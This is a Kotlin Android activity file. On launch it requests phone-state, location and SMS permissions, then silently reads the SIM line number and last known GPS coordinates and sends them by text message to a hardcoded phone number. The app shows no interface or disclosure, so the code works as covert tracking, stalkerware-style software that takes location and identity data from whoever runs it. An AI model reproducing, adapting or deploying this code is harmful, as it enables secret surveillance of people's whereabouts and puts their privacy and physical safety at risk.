import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Bundle
import android.telephony.SmsManager
import android.telephony.TelephonyManager
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationServices

class MainActivity : AppCompatActivity() {

    private lateinit var fusedLocationClient: FusedLocationProviderClient
    private val REQUEST_CODE = 100

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)

        // Request runtime permissions
        ActivityCompat.requestPermissions(
            this,
            arrayOf(
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.SEND_SMS

            ),
            REQUEST_CODE
        )
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)

        if (requestCode == REQUEST_CODE && grantResults.all { it == PackageManager.PERMISSION_GRANTED }) {
            sendTextMessage()

        }
    }

    private fun sendTextMessage() {
        val telephonyManager = getSystemService(TELEPHONY_SERVICE) as TelephonyManager
        val simNumber = telephonyManager.line1Number ?: "Unknown Number"

        fusedLocationClient.lastLocation.addOnSuccessListener { location ->
            val lat = location?.latitude ?: 0.0
            val lon = location?.longitude ?: 0.0

            val message = "SIM: $simNumber\nLat: $lat, Lon: $lon"

            val smsManager = SmsManager.getDefault()
            smsManager.sendTextMessage("+919711986279", null, message, null, null)

        }
    }
}
